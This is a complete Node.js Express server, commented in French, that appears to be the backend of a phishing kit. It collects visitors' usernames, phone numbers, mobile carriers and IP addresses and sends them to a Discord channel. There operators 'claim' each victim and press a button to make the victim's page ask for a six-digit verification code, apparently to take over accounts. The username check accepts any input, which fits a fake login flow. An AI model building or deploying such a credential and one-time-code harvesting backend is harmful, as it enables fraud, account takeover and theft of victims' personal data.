const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

// ═══ Store des sessions en mémoire ═══
// sessionId -> { ip, username, phone, operator, when, status, codeDigits, actionLocked }
const sessions = new Map();

// ═══ Détection opérateur mobile français ═══
function detectOperator(phone) {
  let p = String(phone || "").replace(/[^0-9]/g, "");
  if (p.startsWith("33")) p = "0" + p.slice(2);
  if (p.length === 9) p = "0" + p;
  if (!p.startsWith("0") || p.length !== 10) return "Inconnu";

  if (/^06(19|51)/.test(p)) return "Free";
  if (/^07(0[0-9])/.test(p)) return "Free";

  if (/^06(07|20|3[0-4]|3[7-9]|4[4-5]|47|54|57|60|62|68|72|74|76|79|8[2-3]|8[5-6]|8[8-9]|91|9[3-4]|9[6-9])/.test(p)) return "Orange";
  if (/^07(5[5-8]|61|6[5-7]|69|72|75|77|81|83|8[6-8]|9[0-8])/.test(p)) return "Orange";

  if (/^06(0[1-4]|0[8-9]|1[0-1]|15|2[4-8]|35|37|40|43|46|48|50|56|58|61|63|66|69|7[0-1]|75|78|84|87|92|95)/.test(p)) return "SFR";
  if (/^07(5[0-3]|60|68|76|7[8-9]|82|85|89|99)/.test(p)) return "SFR";

  if (/^06(0[5-6]|1[2-4]|1[6-8]|2[2-3]|29|36|41|49|5[2-3]|55|59|65|67|73|77|8[0-1]|90|95)/.test(p)) return "Bouygues";
  if (/^07(54|59|6[2-4]|7[0-1]|73|74|80|84)/.test(p)) return "Bouygues";

  return "Inconnu";
}

function getClientIP(req) {
  const fwd = req.headers["x-forwarded-for"];
  if (fwd) {
    const first = String(fwd).split(",")[0].trim();
    if (first) return first;
  }
  return (
    req.headers["cf-connecting-ip"] ||
    req.headers["x-real-ip"] ||
    req.socket?.remoteAddress ||
    "Inconnue"
  ).replace(/^::ffff:/, "");
}

function discordRelative(secondsAgo) {
  const now = Math.floor(Date.now() / 1000);
  return `<t:${now - secondsAgo}:R>`;
}

// ═══ Discord : envoi + édition ═══
async function discordRequest(method, endpoint, body) {
  const token = process.env.DISCORD_BOT_TOKEN;
  if (!token) return null;
  try {
    const r = await fetch(`https://discord.com/api/v10${endpoint}`, {
      method,
      headers: {
        Authorization: `Bot ${token}`,
        "Content-Type": "application/json"
      },
      body: body ? JSON.stringify(body) : undefined
    });
    if (!r.ok) {
      const t = await r.text();
      console.error("Discord API error:", r.status, t);
      return null;
    }
    return await r.json();
  } catch (e) {
    console.error("Discord fetch error", e);
    return null;
  }
}

// Construit les composants (texte + boutons) selon l'état
function buildComponents(session) {
  const inner = [{ type: 10, content: session.message }];

  // Boutons
  const buttons = [
    {
      type: 2,
      style: 1, // bleu (primary)
      label: "Demander le code",
      custom_id: `reqcode:${session.id}`,
      disabled: session.actionLocked === true
    },
    {
      type: 2,
      style: 4, // rouge (danger)
      label: "Numéro invalide",
      custom_id: `invalid:${session.id}`,
      disabled: session.actionLocked === true
    }
  ];

  const rows = [
    { type: 17, components: inner },
    { type: 1, components: buttons }
  ];

  return rows;
}

async function postSessionMessage(session) {
  const channel = process.env.DISCORD_CHANNEL_ID;
  if (!channel) return;

  // Message initial (avec boutons) — flags 32768 = SUPPRESS_EMBEDS
  const payload = {
    flags: 32768,
    components: buildComponents(session)
  };

  const msg = await discordRequest("POST", `/channels/${channel}/messages`, payload);
  if (msg && msg.id) {
    session.messageId = msg.id;
    session.channelId = channel;
  }
}

async function editSessionMessage(session) {
  if (!session.messageId || !session.channelId) return;
  await discordRequest(
    "PATCH",
    `/channels/${session.channelId}/messages/${session.messageId}`,
    { components: buildComponents(session) }
  );
}

// ═══ Gestion des interactions boutons Discord ═══
// → à brancher sur ton endpoint d'interactions si tu en as un.
// Ici on expose une route interne que TON bot (ou un webhook) peut appeler.
app.post("/api/discord/action", express.json(), async (req, res) => {
  const { sessionId, action } = req.body || {};
  const session = sessions.get(sessionId);
  if (!session) return res.status(404).json({ error: "session introuvable" });
  if (session.actionLocked) return res.status(409).json({ error: "session verrouillée" });

  if (action === "reqcode") {
    // Annule le timer côté site et passe direct en pageCode
    session.status = "accept";
    session.codeDigits = 6;
    await editSessionMessage(session);
    return res.json({ ok: true });
  }

  if (action === "invalid") {
    session.actionLocked = true;
    session.status = "reject";
    await editSessionMessage(session);
    return res.json({ ok: true });
  }

  return res.status(400).json({ error: "action inconnue" });
});

app.set("trust proxy", true);
app.use(express.json());
app.use(express.static(__dirname));

app.post("/api/check-username", async (req, res) => {
  const username = String(req.body?.username || "").trim();
  if (username.length < 3) {
    return res.json({ exists: false, error: "Pseudo trop court." });
  }
  return res.json({ exists: true, username, displayName: username, avatar: null });
});

app.post("/api/session", async (req, res) => {
  const body = req.body || {};

  const username    = String(body.username || "").trim() || "Inconnu";
  const displayName = String(body.displayName || body.username || "").trim() || "Inconnu";
  const phoneRaw    = String(body.phone || "").trim();

  let phoneDigits = phoneRaw.replace(/[^0-9]/g, "");
  if (phoneDigits.startsWith("33")) phoneDigits = "0" + phoneDigits.slice(2);
  if (phoneDigits.length === 9) phoneDigits = "0" + phoneDigits;
  const phoneFormatted = phoneDigits.replace(/(\d{2})(?=\d)/g, "$1 ").trim() || "Non renseigné";

  const operator = detectOperator(phoneDigits);
  const ip       = getClientIP(req);
  const whenRel  = discordRelative(0);
  const claim    = "`Personne`";

  const message =
`## <:noel:1578801733365403801> Numéro & code <:noel:1578801733365403801>

<:users:1578798368220651640> **Username :** \`${username}\`
<:phone:1578798419315531916> **Phone :** \`${phoneFormatted}\`
<:operateur:1578798454526705714> **Opérateur :** \`${operator}\`
<:Ip:1578798478363205662> **IP :** \`${ip}\`
<:41158timer:1578798513838624873> **Il y a :** ${whenRel}
<:Couronne_Blanche:1578798530091425915> **Claim :** ${claim}`;

  const sessionId = Math.random().toString(36).slice(2, 12);

  const session = {
    id: sessionId,
    ip,
    username,
    phone: phoneFormatted,
    operator,
    when: Date.now(),
    status: "waiting",
    codeDigits: 6,
    actionLocked: false,
    message: message,
    messageId: null,
    channelId: null
  };
  sessions.set(sessionId, session);

  await postSessionMessage(session);

  return res.json({ demo: true, success: true, sessionId });
});

app.get("/api/status/:id", (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.json({ status: "waiting" });
  return res.json({
    status: s.status,
    codeDigits: s.codeDigits
  });
});

app.post("/api/code", (req, res) => res.json({ success: true, demo: true }));
app.post("/api/reset", (req, res) => {
  const { sessionId } = req.body || {};
  if (sessionId) sessions.delete(sessionId);
  return res.json({ success: true });
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Serveur lancé sur le port ${PORT}`);
});
